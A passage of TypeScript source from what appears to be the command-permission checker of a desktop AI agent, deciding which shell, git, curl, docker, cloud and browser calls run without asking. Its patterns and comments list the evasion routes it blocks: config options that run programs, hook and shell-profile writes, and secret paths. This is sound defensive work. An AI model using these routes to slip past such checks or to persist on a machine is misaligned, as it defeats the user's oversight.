  return !args.some((arg) => arg.dynamic || /^(-[A-Za-z]*e|--rsh|--rsync-path)/.test(arg.text) || (!arg.text.startsWith("-") && (/^[^/]*:/.test(arg.text) || arg.text.startsWith("rsync://"))));
}

/**
 * curl may only GET: no data, form, upload or config-file options, any `-X` must be GET or HEAD, and nothing in it may be
 * only known when it runs. A GET can still trigger something on the far side; that's accepted.
 * @param args curl's arguments.
 * @returns Whether it runs without asking.
 */
function curlRuns(args: readonly ShellWord[]): boolean {
  for (let index = 0; index < args.length; index += 1) {
    const text = args[index].text;
    if (args[index].dynamic || /^-[A-Za-z]*[dFTK]/.test(text) || /^--(data|form|upload-file|json|post|config)/.test(text)) {
      return false;
    }
    // gopher://, telnet://, smtp:// and the rest can send anything; only web addresses and local files are reads.
    if (/^[a-z][a-z0-9+.-]*:\/\//i.test(text) && !/^(https?|file):\/\//i.test(text)) {
      return false;
    }
    const method = /^(?:-[A-Za-z]*X|--request)=?(.*)$/.exec(text);
    if (method) {
      const value = method[1] !== "" ? method[1] : (args[index + 1]?.text ?? "");
      if (!/^(GET|HEAD)$/i.test(value)) {
        return false;
      }
    }
  }
  return true;
}

/**
 * git runs when its options before the subcommand are known and safe, the subcommand stays on this Mac or only
 * downloads, and nothing in it runs another program (`-c core.pager=…`, `rebase --exec`, `submodule foreach`,
 * `--upload-pack`, `grep -O`).
 * @param args git's arguments.
 * @returns Whether it runs without asking.
 */
function gitRuns(args: readonly ShellWord[]): boolean {
  let index = 0;
  while (index < args.length && args[index].text.startsWith("-")) {
    const flag = args[index].text;
    if (flag === "-c") {
      const setting = args[index + 1];
      if (setting === undefined || setting.dynamic || GIT_RISKY_CONFIG.test(setting.text)) {
        return false;
      }
      index += 2;
    } else if (flag === "-C" || flag === "--git-dir" || flag === "--work-tree" || flag === "--namespace") {
      index += 2;
    } else if (GIT_PLAIN_FLAGS.has(flag) || /^--(git-dir|work-tree|namespace)=/.test(flag)) {
      index += 1;
    } else {
      return false;
    }
  }
  const subcommand = args[index];
  if (subcommand === undefined) {
    return true;
  }
  if (subcommand.dynamic || !GIT_LOCAL.has(subcommand.text)) {
    return false;
  }
  const sub = subcommand.text;
  const rest = args.slice(index + 1);
  if (rest.some((arg) => gitRunsProgram(sub, arg.text))) {
    return false;
  }
  if (sub === "config" && !gitConfigRuns(rest)) {
    return false;
  }
  // `git clone -c core.fsmonitor=…` writes the setting into the new repo and runs it straight away.
  if ((sub === "clone" || sub === "submodule") && rest.some((arg) => /^(-c|--config)(=|$)/.test(arg.text))) {
    return false;
  }
  // `git maintenance start`/`register` sets up a background job that keeps running git later.
  if (sub === "maintenance" && rest.some((arg) => /^(start|register|unregister|stop)$/.test(arg.text))) {
    return false;
  }
  if (/^(clone|fetch|pull|ls-remote|submodule|remote|archive)$/.test(sub) && rest.some((arg) => arg.dynamic)) {
    return false;
  }
  if ((sub === "submodule" && rest.some((arg) => arg.text === "foreach")) || (sub === "bisect" && rest.some((arg) => arg.text === "run"))) {
    return false;
  }
  return !(sub === "rebase" && rest.some((arg) => /^(-x|--exec)/.test(arg.text)));
}

/**
 * `git config` that only reads (`--get`, `--list`) runs, whatever the key. A write runs only in this repo and only
 * for a setting that can't run a program or change where git connects; `--global`, `--system` and `--file` writes
 * last beyond the task (`init.templateDir` would plant hooks in every new clone), so they ask.
 * @param args The words after `config`.
 * @returns Whether it runs without asking.
 */
function gitConfigRuns(args: readonly ShellWord[]): boolean {
  if (args.some((arg) => arg.dynamic)) {
    return false;
  }
  const texts = args.map((arg) => arg.text);
  const names = texts.filter((text) => !text.startsWith("-"));
  const writes = texts.some((text) => /^(--add|--unset|--unset-all|--replace-all|--rename-section|--remove-section|--edit|-e)$/.test(text));
  // A read is `--get key [pattern]`, `--list`, the newer `get key` / `list`, or a bare `key`: never more words than that,
  // so `git config core.fsmonitor 'cmd' get` (a write whose value is followed by "get") isn't one.
  const readFlag = texts.some((text) => /^(--get|--get-all|--get-regexp|--get-urlmatch|--list|-l)$/.test(text));
  const readWord = names[0] === "get" || names[0] === "list";
  if (!writes && ((readFlag && names.length <= 2) || (readWord && names.length <= 2) || names.length === 1)) {
    return true;
  }
  return !texts.some((text) => /^(--global|--system|--file|-f|--blob|--worktree)(=|$)/.test(text)) && !names.some((text) => GIT_RISKY_CONFIG.test(text));
}

/**
 * @param sub The git subcommand.
 * @param text One of its arguments.
 * @returns Whether that argument makes git run a program or write a file elsewhere: a GIT_RUN_OPTIONS long option or
 * any shortening of one, `grep -O`, or `clone`/`ls-remote`/`archive` `-u`.
 */
function gitRunsProgram(sub: string, text: string): boolean {
  const long = /^--([a-z-]+)/.exec(text);
  if (long && GIT_RUN_OPTIONS.some((option) => option.startsWith(long[1]))) {
    return true;
  }
  if (sub === "grep" && /^-[^-]*O/.test(text)) {
    return true;
  }
  return /^(clone|ls-remote|archive)$/.test(sub) && /^-[^-]*u/.test(text);
}

/**
 * gh runs for its look-only subcommands (the "Always allow" list), `gh auth status`, and `gh api` calls that only
 * read: a GET, or a GraphQL query that isn't a mutation.
 * @param args gh's arguments.
 * @returns Whether it runs without asking.
 */
function ghRuns(args: readonly ShellWord[]): boolean {
  const [first, second] = args;
  if (first === undefined || args.some((arg) => arg.dynamic || arg.text === "--")) {
    return false;
  }
  if (first.text === "api") {
    return ghApiRuns(args.slice(1));
  }
  if ((first.text === "auth" && second?.text === "status" && !args.some((arg) => /^(-[A-Za-z]*t|--show-token)(=|$)/.test(arg.text))) || /^(--version|version|--help|help)$/.test(first.text)) {
    return true;
  }
  return RULE_PROGRAMS.gh.only.includes(`${first.text} ${second?.text ?? ""}`);
}

/**
 * @param args `gh api`'s arguments.
 * @returns Whether the call only reads: GraphQL without "mutation", or REST with GET/HEAD or no fields (fields
 * without a method make gh POST).
 */
function ghApiRuns(args: readonly ShellWord[]): boolean {
  if (args.some((arg) => arg.text.startsWith("--input"))) {
    return false;
  }
  let method: string | null = null;
  for (let index = 0; index < args.length; index += 1) {
    const found = /^(?:-X|--method)=?(.*)$/.exec(args[index].text);
    if (found) {
      method = (found[1] !== "" ? found[1] : (args[index + 1]?.text ?? "")).toUpperCase();
    }
  }
  if (args.some((arg) => arg.text === "graphql")) {
    // The query must be written out here: one read from a file (`query=@m.gql`) or a variable could be a mutation.
    return method === null && !args.some((arg) => arg.dynamic || /mutation|=@|^@/i.test(arg.text));
  }
  if (method !== null) {
    return method === "GET" || method === "HEAD";
  }
  return !args.some((arg) => /^(-f|-F|--field|--raw-field)/.test(arg.text));
}

/**
 * npm, pnpm, yarn and bun run for subcommands that stay on this Mac, and pnpm/yarn/bun also for a package.json
 * script by name, but never to publish, log in or change access.
 * @param name The package manager.
 * @param args Its arguments.
 * @returns Whether it runs without asking.
 */
function packageManagerRuns(name: string, args: readonly ShellWord[]): boolean {
  // A publish word anywhere asks: an option's value can stand where the subcommand seems to be (`npm --tag test publish`).
  if (args.some((arg) => arg.dynamic || PACKAGE_ACCOUNT.has(arg.text) || /^(-e|--eval|-p|--print)(=|$)/.test(arg.text))) {
    return false;
  }
  const sub = args.find((arg) => !arg.text.startsWith("-"));
  if (sub === undefined) {
    return args.length === 0 || args.every((arg) => /^(-v|--version|-h|--help)$/.test(arg.text));
  }
  const after = args.slice(args.indexOf(sub) + 1).filter((arg) => !arg.text.startsWith("-"));
  if (sub.text === "config") {
    return after.length >= 1 && /^(get|list|ls)$/.test(after[0].text) && after.length <= 2;
  }
  // `yarn node -e …`, `pnpm git push`: a program YOLO knows goes through its own rule.
  if (name !== "npm" && YOLO_PROGRAMS[sub.text] !== undefined && !PACKAGE_LOCAL.has(sub.text)) {
    return segmentRuns(args.slice(args.indexOf(sub)));
  }
  if (/^(exec|x|dlx)$/.test(sub.text)) {
    return execRuns(args.slice(args.indexOf(sub) + 1));
  }
  if (OUTWARD_PACKAGES.test(sub.text)) {
    return false;
  }
  if (PACKAGE_LOCAL.has(sub.text) || (name === "bun" && /\.[cm]?[jt]sx?$/.test(sub.text))) {
    return true;
  }
  return name !== "npm" && /^[a-z][\w:.-]*$/.test(sub.text) && !["login", "adduser", "publish"].includes(sub.text);
}

/**
 * An interpreter runs a script file (YOLO's bargain), or `python -m` one of PYTHON_MODULES. Inline code (`-c`, `-e`),
 * standard input, `/dev/…` or a script name only known when it runs asks.
 * @param args The interpreter's arguments.
 * @returns Whether it runs without asking.
 */
function interpreterRuns(args: readonly ShellWord[], family: keyof typeof INTERPRETER_PLAIN_FLAG | "other" = "other"): boolean {
  const plain = family === "other" ? null : INTERPRETER_PLAIN_FLAG[family];
  for (let index = 0; index < args.length; index += 1) {
    const arg = args[index];
    if (arg.dynamic) {
      return false;
    }
    if (family === "python" && arg.text === "-m") {
      return PYTHON_MODULES.has(args[index + 1]?.text ?? "");
    }
    if (/^(-V|-v|--version|-h|--help)$/.test(arg.text)) {
      return true;
    }
    if (!arg.text.startsWith("-")) {
      return !arg.glob && !arg.text.startsWith("/dev/");
    }
    // Only options known to take no value may come before the script: one that takes a value (`-W ignore`,
    // `-I lib`) would make the value look like the script and hide a later `-c`.
    if (plain === null || !plain.test(arg.text)) {
      return false;
    }
  }
  return false;
}

/**
 * Per interpreter, the options that take no value and run no code, so a word after them is still the script. Inline
 * code (`-c`, `-e`, `--eval=…`, a glued `-cCODE`) never matches. Other interpreters (ruby, perl, php, tsx…) get none:
 * their letters mean different things (`ruby -S` runs a program from PATH, `php -d` takes a value).
 */
const INTERPRETER_PLAIN_FLAG = {
  python: /^-[uBOqsSbd]+$/,
  node: /^--(inspect(-brk)?|enable-source-maps|no-warnings|no-deprecation|test|watch|trace-warnings|trace-uncaught|preserve-symlinks|max-old-space-size=\d+|stack-size=\d+|unhandled-rejections=[a-z]+)$/,
  deno: /^(-A|--allow-[a-z-]+(=[^\s=]*)?|--quiet|-q|--watch|--check)$/,
} as const;

/**
 * A shell runs a script file (YOLO's bargain) or `-c` code that is itself allowed. Reading commands from standard
 * input, an unknown option, or a script only known when it runs (`bash <(…)`) asks.
 * @param args The shell's arguments.
 * @returns Whether it runs without asking.
 */
function shellRuns(args: readonly ShellWord[]): boolean {
  let index = 0;
  let runsCode = false;
  while (index < args.length) {
    const arg = args[index];
    if (arg.dynamic) {
      return false;
    }
    if (/^[-+][A-Za-z]+$/.test(arg.text)) {
      const letters = arg.text.slice(1);
      // -s and -i read commands from you; -k (keyword) passes `NAME=value` words into programs' environments.
      if (arg.text.startsWith("-") && /[sik]/.test(letters)) {
        return false;
      }
      runsCode ||= arg.text.startsWith("-") && letters.includes("c");
      // `-o NAME` and `-O NAME` take a value each, even inside a cluster (`-eo pipefail`).
      index += 1 + (letters.match(/[oO]/g)?.length ?? 0);
    } else if (/^--(norc|noprofile|login|posix|noediting)$/.test(arg.text)) {
      index += 1;
    } else if (arg.text.startsWith("-")) {
      return false;
    } else if (runsCode) {
      return yoloCommandRuns(arg.text);
    } else {
      return !arg.glob && !arg.text.startsWith("/dev/");
    }
  }
  return false;
}

/**
 * `timeout [-s SIG] [-k N] DURATION command…` runs the command, which must be allowed.
 * @param args timeout's arguments.
 * @returns Whether it runs without asking.
 */
function timeoutRuns(args: readonly ShellWord[]): boolean {
  let index = 0;
  while (index < args.length && /^-[sk]$/.test(args[index].text)) {
    index += 2;
  }
  if (!/^\d+(\.\d+)?[smhd]?$/.test(args[index]?.text ?? "")) {
    return false;
  }
  return segmentRuns(args.slice(index + 1));
}

/**
 * `caffeinate [-dimsu] [-t N] [-w PID] [command…]` keeps the Mac awake, and runs the command if given, which must be allowed.
 * @param args caffeinate's arguments.
 * @returns Whether it runs without asking.
 */
function caffeinateRuns(args: readonly ShellWord[]): boolean {
  let index = 0;
  while (index < args.length && args[index].text.startsWith("-")) {
    if (/^-[tw]$/.test(args[index].text)) {
      index += 2;
    } else if (/^-[dimsu]+$/.test(args[index].text)) {
      index += 1;
    } else {
      return false;
    }
  }
  return segmentRuns(args.slice(index));
}

/**
 * `env [-i] [-u NAME] [NAME=value…] command…` runs the command, which must be allowed. Plain `env` prints every
 * variable, which can include tokens, so it asks.
 * @param args env's arguments.
 * @returns Whether it runs without asking.
 */
function envRuns(args: readonly ShellWord[]): boolean {
  let index = 0;
  while (index < args.length) {
    const text = args[index].text;
    if (text === "-u") {
      index += 2;
    } else if (text === "-i" || text === "--ignore-environment") {
      index += 1;
    } else if (!args[index].dynamic && /^[A-Za-z_][A-Za-z0-9_]*=/.test(text)) {
      if (variableSteers(text.split("=")[0])) {
        return false;
      }
      index += 1;
    } else {
      break;
    }
  }
  return index < args.length && segmentRuns(args.slice(index));
}

/**
 * Docker on this Mac is fine (build, run, logs…); pushing images or logging in asks.
 * @param args docker's arguments.
 * @returns Whether it runs without asking.
 */
function dockerRuns(args: readonly ShellWord[]): boolean {
  // `--host`/`-H`/`--context` before the subcommand point docker at another machine's daemon, maybe production.
  const subAt = args.findIndex((arg) => !arg.text.startsWith("-"));
  const globals = subAt === -1 ? args : args.slice(0, subAt);
  if (globals.some((arg) => /^(-H|--host|--context|-c)(=|$)/.test(arg.text))) {
    return false;
  }
  // A push hides in buildx options too (`--output=type=registry`, `push=true`, `imagetools create`).
  if (args.some((arg) => arg.dynamic || arg.text === "--push" || arg.text === "push" || arg.text === "login" || arg.text === "imagetools" || /push=true|type=registry/.test(arg.text))) {
    return false;
  }
  // `run`/`exec` start a container with whatever command and network access it's given, and can mount your home
  // folder (`-v ~:/h`), so they ask; building, listing, logs and compose up/down don't.
  if (args.some((arg) => arg.text === "run" || arg.text === "exec")) {
    return false;
  }
  return subcommandIn(args, ["ps", "images", "logs", "inspect", "build", "compose", "stop", "start", "restart", "rm", "rmi", "pull", "version", "info", "stats", "top", "volume", "network", "system", "image", "container", "buildx"]);
}

/**
 * ffmpeg reading or converting files is fine; sending to a stream or server (an output URL, `-method`, `-listen`) asks.
 * @param args Its arguments.
 * @returns Whether it runs without asking.
 */
function ffmpegRuns(args: readonly ShellWord[]): boolean {
  // A link anywhere in an output word counts (`-f tee '[f=mpegts]udp://host:5000'`), not only at its start.
  return !args.some((arg, at) => arg.dynamic || (/[a-z][a-z0-9+.-]*:\/\//i.test(arg.text) && args[at - 1]?.text !== "-i") || /^-(method|post_data|content_type|listen)$/.test(arg.text));
}

/**
 * Whether an `spctl` command only reads Gatekeeper's verdict or status. An allow-list, because its changing verbs
 * keep growing (`developer-mode enable-terminal`, `kext-consent add`, `-add`).
 * @param args Its arguments.
 * @returns Whether it may run in YOLO.
 */
function spctlRuns(args: readonly ShellWord[]): boolean {
  const flags = /^(--assess|-a|--status|--test-devid-status|-v+|--verbose|--raw|-t|--type|--context)$/;
  return args.length > 0 && args.every((arg, at) => {
    if (arg.dynamic) {
      return false;
    }
    if (flags.test(arg.text) || /^(-t|--type|--context)$/.test(args[at - 1]?.text ?? "")) {
      return true;
    }
    return /^[./~]/.test(arg.text);
  });
}

/**
 * Whether a shell command writes a file that changes how RyanBot or Claude Code behaves, or that runs by itself later
 * (`~/.zshrc`, `.git/hooks/…`, a LaunchAgent, AGENTS.md), including through a `cd` (`cd .git && cp x hooks/pre-push`),
 * a link to such a folder, copying into `.git`, or a redirect whose target is only known when it runs. Reading those
 * with a look-only command is fine.
 * @param command The command line.
 * @returns Whether it should still ask in YOLO.
 */
export function writesPersistent(command: string): boolean {
  const folders: string[] = [];
  for (const segment of shellSegments(command)) {
    // `~/{.ssh,.zshrc}` names `~/.ssh` once the shell expands it; a list that can't be expanded asks anyway.
    const words = expandBraces(segment) ?? segment;
    const start = programIndex(words);
    const program = typeof start === "number" && !words[start].dynamic ? baseName(words[start].text) : "";
    const gitSub = program === "git" && typeof start === "number" ? (words.slice(start + 1).find((word) => !word.text.startsWith("-"))?.text ?? "") : "";
    const reader = READ_COMMANDS.has(program) || GIT_READERS.has(gitSub) || CHECK_COMMANDS.has(program);
    for (let index = 0; index < words.length; index += 1) {
      const word = words[index];
      if ((word.text === "cd" || word.text === "pushd") && words[index + 1]) {
        // `cd .git && cd hooks` ends up in .git/hooks, so a relative cd joins the folder before it.
        const target = words[index + 1].text.replace(/\/+$/, "");
        const last = folders.at(-1);
        folders.push(/^[/~]/.test(target) || last === undefined ? target : `${last}/${target}`);
        index += 1;
        continue;
      }
      if (word.redirect && word.dynamic) {
        return true;
      }
      // `F=~/.zshrc;` on its own writes nothing; where $F is used later is checked with the value filled in
      // (yoloCommandRuns → fillVariables).
      if (start === null && !word.redirect && !word.dynamic && /^[A-Za-z_][A-Za-z0-9_]*=/.test(word.text)) {
        continue;
      }
      // A pattern can name a protected place without spelling it (`.git/hook?/`, `~/.zsh?c`).
      if (word.glob && (word.redirect || !reader) && (/\.git|Library\/|SOUL|AGENTS|CLAUDE|GEMINI|bin\//i.test(word.text) || word.text.split("/").some((part) => part.startsWith(".") && /[*?[]/.test(part)))) {
        return true;
      }
      const parts = [word.text, ...word.text.split(/[\s:="']+/)].filter((part) => part !== "");
      const candidates = parts.flatMap((part) => [part, ...folders.map((folder) => `${folder}/${part}`)]).flatMap((path) => [path, realPath(path)]);
      const named = candidates.some((path) => PERSISTENT_PATH.test(path) || /(^|\/)\.git\/?$/.test(path));
      if (named && (word.redirect || !reader)) {
        return true;
      }
    }
    const inner = typeof start === "number" && program !== "" ? innerCommand(words, start) : null;
    if (inner !== null && writesPersistent(inner)) {
      return true;
    }
  }
  return false;
}

/** Commands that only check whether a file exists or what kind it is (`[ -d .git ]`), so naming `.git` in them writes nothing. */
const CHECK_COMMANDS = new Set(["test", "[", "[["]);

/**
 * Finds a simple command's program, past variable assignments (`X=1 git …`), redirects and words that run the rest
 * (`sudo`, `env`, `xargs`, `nohup`, `timeout 5`).
 * @param words The simple command.
 * @returns Its program's index; null when there's none; "hidden" when a wrapper takes the command from a string or
 * opens a shell (`env -S '…'`, `sudo -s`).
 */
function programIndex(words: readonly ShellWord[]): number | null | "hidden" {
  let index = 0;
  while (index < words.length) {
    const word = words[index];
    if (word.redirect || (!word.dynamic && /^[A-Za-z_][A-Za-z0-9_]*=/.test(word.text))) {
      index += 1;
      continue;
    }
    const name = word.dynamic ? "" : baseName(word.text);
    if (!WRAPPERS.has(name)) {
      return index;
    }
    index += 1;
    const valueFlags = WRAPPER_VALUE_FLAGS[name] ?? [];
    while (index < words.length && words[index].text.startsWith("-") && words[index].text !== "-") {
      const flag = words[index].text;
      if ((name === "env" && /^(-[A-Za-z]*S|--split-string)/.test(flag)) || ((name === "sudo" || name === "doas") && /^(-[A-Za-z]*[si]|--shell|--login)$/.test(flag))) {
        return "hidden";
      }
      index += valueFlags.includes(flag) ? 2 : 1;
    }
    if (name === "timeout") {
      index += 1;
    }
  }
  return null;
}

/**
 * Cloud and cluster tools ask unless some word is a look-only action and none changes anything, wherever they sit
 * (`gcloud compute instances delete list` asks), and always when they read stored secrets.
 * @param args The tool's arguments.
 * @returns Whether it should still ask in YOLO.
 */
function cloudOutward(args: readonly ShellWord[]): boolean {
  if (args.some((arg) => arg.dynamic || CLOUD_SECRET.test(arg.text))) {
    return true;
  }
  // Write words count anywhere; a read word only where it can't be an option's value (`--query status`), so a value
  // can't make a write look like a read.
  const words = args.filter((arg) => !arg.text.startsWith("-")).map((arg) => arg.text);
  const actions = args.filter((arg, at) => !arg.text.startsWith("-") && !/^--?[A-Za-z][\w-]*$/.test(args[at - 1]?.text ?? "")).map((arg) => arg.text);
  return words.some((word) => CLOUD_WRITE_ACTION.test(word)) || !actions.some((word) => CLOUD_READ_ACTION.test(word));
}

/**
 * Whether an aws command only copies from S3 into /tmp (`aws s3 cp s3://bucket/key /tmp/file`), which downloads and
 * changes nothing in the cloud. Any option that takes a value, an upload, or a destination outside /tmp still asks.
 * @param args The arguments after `aws`.
 * @returns Whether it's such a download.
 */
function s3DownloadToTmp(args: readonly ShellWord[]): boolean {
  if (args.some((arg) => arg.dynamic || CLOUD_SECRET.test(arg.text))) {
    return false;
  }
  // The shell reader leaves the `2` of `2>&1` behind as a word of its own; aws would refuse it as an argument anyway.
  const kept = args.filter((arg, at) => !HARMLESS_REDIRECT.test(arg.text) && !(at === args.length - 1 && /^[12]$/.test(arg.text)));
  const flags = kept.filter((arg) => arg.text.startsWith("-")).map((arg) => arg.text);
  const words = kept.filter((arg) => !arg.text.startsWith("-")).map((arg) => arg.text);
  if (!flags.every((flag) => S3_DOWNLOAD_FLAGS.has(flag)) || words.length !== 4) {
    return false;
  }
  const [service, action, source, destination] = words;
  return (
    service === "s3" &&
    (action === "cp" || action === "sync") &&
    source.startsWith("s3://") &&
    /^\/(private\/)?tmp\/[^\s]*$/.test(destination) &&
    !destination.split("/").includes("..")
  );
}

/** Options an S3 download to /tmp may carry: none of them takes a value. */
const S3_DOWNLOAD_FLAGS = new Set(["--recursive", "--quiet", "--only-show-errors", "--no-progress", "--dryrun"]);

/**
 * The command a shell's `-c` or `eval` runs, so checks can look inside it.
 * @param words The simple command.
 * @param start Its program's index.
 * @returns The inner command, or null when there isn't one.
 */
function innerCommand(words: readonly ShellWord[], start: number): string | null {
  const name = baseName(words[start].text);
  const args = words.slice(start + 1);
  if (name === "eval") {
    return args.map((arg) => arg.text).join(" ");
  }
  if (!SHELLS.has(name)) {
    return null;
  }
  const at = args.findIndex((arg) => /^-[A-Za-z]*c[A-Za-z]*$/.test(arg.text));
  return at === -1 ? null : (args[at + 1]?.text ?? null);
}

/**
 * @param path A program as written.
 * @returns Its last path part: `/usr/bin/git` is git.
 */
function baseName(path: string): string {
  return path.slice(path.lastIndexOf("/") + 1);
}

/**
 * @param toolName The tool.
 * @param input Its input.
 * @returns Whether the call only reads: file reads away from secrets, web pages, a connector's get/list/search
 * tools, browsing without typing or clicking, Time Center's own tools, and shell commands built only of read commands.
 */
export function looksOnly(toolName: string, input: Record<string, unknown>): boolean {
  if (READ_TOOLS.includes(toolName) || toolName === "WebFetch" || toolName.startsWith(`mcp__${SERVER_NAME}__`)) {
    return true;
  }
  if (FILE_READ_TOOLS.has(toolName)) {
    return readsSafely(toolName, input);
  }
  if (toolName === "Bash") {
    return readOnlyCommand(String(input.command ?? ""));
  }
  const parts = /^mcp__(.+?)__(.+)$/.exec(toolName);
  if (!parts) {
    return false;
  }
  const [, server, tool] = parts;
  if (server === "playwright") {
    return BROWSER_READS.has(tool) && !(tool === "browser_tabs" && input.action !== undefined && input.action !== "list");
  }
  if (server === CHROME_SERVER) {
    if (tool === "navigate") {
      return chromeNavigateLooks(input);
    }
    return CHROME_READS.has(tool) || (tool === "computer" && CHROME_LOOKS.has(String(input.action)) && input.save_to_disk !== true);
  }
  if (server === "fetch") {
    return true;
  }
  return connectorReads(tool);
}

/**
 * Whether opening an address in Ryan's Chrome only looks: a plain web address, without `force` (which throws away
 * unsaved changes) and not back/forward (which can send a form again). A page RyanBot just read could hold a link
 * that does something when visited signed in; that's the remaining risk of looking freely.
 * @param input The navigate tool's input.
 * @returns Whether it runs without a card.
 */
function chromeNavigateLooks(input: Record<string, unknown>): boolean {
  const url = typeof input.url === "string" ? input.url.trim() : "";
  if (input.force === true || url === "" || /^(back|forward)$/i.test(url)) {
    return false;
  }
  return !chromeOddAddress(url) && (/^https?:\/\//i.test(url) || !/^[a-z][a-z0-9+.-]*:/i.test(url));
}

/**
 * Whether an address isn't a web page at all (`javascript:`, `data:`, `file:`, `chrome:`…). Opening one in Ryan's
 * Chrome always asks, YOLO too.
 * @param url The address.
 * @returns True for an address that runs code or opens local or browser pages.
 */
export function chromeOddAddress(url: string): boolean {
  return /^\s*(javascript|data|file|chrome|chrome-extension|chrome-search|about|view-source|blob|filesystem|devtools):/i.test(url);
}

/**
 * A file read runs with no card unless it names a place that holds passwords or keys, or (for Grep, which returns
 * what's inside files) searches the whole home folder or above, where those places are.
 * @param toolName Read, Glob, Grep, LS or NotebookRead.
 * @param input Its input.
 * @returns Whether it can run without asking.
 */
function readsSafely(toolName: string, input: Record<string, unknown>): boolean {
  if (SECRET_PATH.test(JSON.stringify(input)) || linkedToolResult(JSON.stringify(input))) {
    return false;
  }
  // A Glob or Grep pattern that climbs (`../../../*`) lists what's above the folder it was given.
  for (const key of ["pattern", "glob"]) {
    if (typeof input[key] === "string" && /(^|\/)\.\.(\/|$)/.test(input[key] as string)) {
      return false;
    }
  }
  return !(toolName === "Grep" && typeof input.path === "string" && coversHome(input.path));
}

/**
 * Whether a shell command only reads: each piece of a pipeline or && chain starts with a read command, used in a
 * read-only way, nothing writes to a file or runs a command inside the command, and no secret is named.
 * @param command The command.
 * @returns Whether it can run without asking.
 */
export function readOnlyCommand(command: string): boolean {
  const pieces = shellPieces(command.trim());
  const filled = fillVariables(command);
  if (pieces === null || TRANSFORMED_VARIABLE.test(command) || SECRET_PATH.test(pieces.flat().join(" ")) || SECRET_PATH.test(filled) || linkedToolResult(filled)) {
    return false;
  }
  return pieces.every(readOnlyPiece);
}

/**
 * Whether a command runs without a card because of rules you gave: every piece either only reads or starts with the
 * words of one of the rules ("gh pr view 6500 -R x" for "gh pr view"). Secrets still always ask.
 * @param command The command.
 * @param rules Commands you chose "Always allow" for.
 * @returns Whether it can run without asking.
 */
export function commandAllowed(command: string, rules: readonly string[]): boolean {
  if (rules.length === 0) {
    return false;
  }
  const pieces = shellPieces(command.trim());
  if (pieces === null || SECRET_PATH.test(pieces.flat().join(" "))) {
    return false;
  }
  // Rules are checked again here, so a damaged or hand-edited setting can't allow more than a card could have offered.
  const ruleWords = rules.map((rule) => rule.split(" ")).filter(safeRule);
  return pieces.every(
    (words) => readOnlyPiece(words) || (!forbiddenFlag(words) && ruleWords.some((rule) => rule.every((word, index) => words[index] === word))),
  );
}

/**
 * The rules an Allow card for a command can offer to always allow: for each piece that doesn't only read, its program
 * and subcommand ("gh pr view" from `gh pr view 6500 -R x`). None unless every such piece is one of RULE_PROGRAMS'
 * look-only subcommands with no option that writes files or runs code, and the command is plain enough to read and
 * names no secret.
 * @param command The command.
 * @returns The rules, each once, or null when "Always" can't be offered.
 */
export function commandRulesFor(command: string): string[] | null {
  const pieces = shellPieces(command.trim());
  if (pieces === null || SECRET_PATH.test(pieces.flat().join(" "))) {
    return null;
  }
  const asking = pieces.filter((words) => !readOnlyPiece(words));
  const rules = asking.map(ruleFor);
  if (asking.length === 0 || asking.some(forbiddenFlag) || !rules.every((rule) => safeRule(rule.split(" ")))) {
    return null;
  }
  return [...new Set(rules)];
}

/**
 * Whether a rule may exist: exactly a program on RULE_PROGRAMS and one of its listed look-only subcommands
 * ("gh pr view", "git log"). Nothing shorter or longer counts.
 * @param words The rule's words, e.g. ["gh", "pr", "view"].
 * @returns Whether it's safe to keep and to match.
 */
export function safeRule(words: readonly string[]): boolean {
  const [program, ...subcommands] = words;
  const spec = ruleProgram(program);
  return spec !== undefined && subcommands.length === spec.depth && spec.only.includes(subcommands.join(" "));
}

/**
 * @param program A program name.
 * @returns What its rules may cover, or undefined when it can't have any.
 */
function ruleProgram(program: string | undefined): RuleProgram | undefined {
  return program !== undefined && Object.hasOwn(RULE_PROGRAMS, program) ? RULE_PROGRAMS[program] : undefined;
}

/**
 * @param words One piece's words.
 * @returns Whether it uses an option its program's rules never cover: git's `-O` or `--output`, or a shortened form of
 * one (`--outp`, `--upload-p`), which git accepts.
 */
function forbiddenFlag(words: readonly string[]): boolean {
  const [program, ...args] = words;
  const spec = ruleProgram(program);
  if (!spec) {
    return false;
  }
  return args.some((arg) => {
    if (spec.shortFlags?.test(arg)) {
      return true;
    }
    const name = arg.startsWith("--") ? arg.slice(2).split("=")[0] : "";
    return name !== "" && (spec.longFlags ?? []).some((flag) => flag.startsWith(name));
  });
}

/**
 * @param words One piece's words.
 * @returns Its program and as many subcommand words as its rules have (two for gh, one for git), or at most two for a
 * program that can't have rules.
 */
function ruleFor(words: string[]): string {
  const [program, ...rest] = words;
  const limit = ruleProgram(program)?.depth ?? 2;
  const subcommands: string[] = [];
  for (const word of rest) {
    if (subcommands.length === limit || !SUBCOMMAND.test(word)) {
      break;
    }
    subcommands.push(word);
  }
  return [program, ...subcommands].join(" ");
}

/**
 * Splits a command into the words of each piece, with quotes removed, the way the shell would. Pieces are separated
 * by `|`, `&&`, `||`, `;` or a new line; `2>&1` and sending output to /dev/null are dropped, since they write no file.
 * Anything else the shell could expand or run (a `$`, a backtick, a glob, another redirect, a lone `&`, a backslash, a
 * word starting with `=`) makes it give up.
 * @param command The command.
 * @returns Each piece's words, or null when the command is empty or uses anything special.
 */
function shellPieces(command: string): string[][] | null {
  const pieces: string[][] = [[]];
  let word: string | null = null;
  let index = 0;
  const endWord = (): void => {
    if (word !== null) {
      pieces[pieces.length - 1].push(word);
      word = null;
    }
  };
  while (index < command.length) {
    const char = command[index];
    const redirect = word === null ? HARMLESS_REDIRECT.exec(command.slice(index)) : null;
    const separator = /^(\|\||&&|\||;|\n)/.exec(command.slice(index));
    if (char === " " || char === "\t") {
      endWord();
      index += 1;
    } else if (redirect) {
      index += redirect[0].length;
    } else if (separator) {
      endWord();
      if (pieces[pieces.length - 1].length === 0) {
        return null;
      }
      pieces.push([]);
      index += separator[0].length;
    } else if (char === "'" || char === '"') {
      const end = command.indexOf(char, index + 1);
      const inner = end < 0 ? "" : command.slice(index + 1, end);
      if (end < 0 || /[\n\r]/.test(inner) || (char === '"' && /[$`\\!]/.test(inner))) {
        return null;
      }
      word = (word ?? "") + inner;
      index = end + 1;
    } else {
      if (!PLAIN_CHAR.test(char) || (char === "=" && word === null)) {
        return null;
      }
      word = (word ?? "") + char;
      index += 1;
    }
  }
  endWord();
  return pieces[pieces.length - 1].length === 0 ? null : pieces;
}

/**
 * @param words One command's words, quotes already removed.
 * @returns Whether it only reads.
 */
function readOnlyPiece(words: string[]): boolean {
  const [program, ...args] = words;
  if (!program || !READ_COMMANDS.has(program)) {
    return false;
  }
  if (program === "find") {
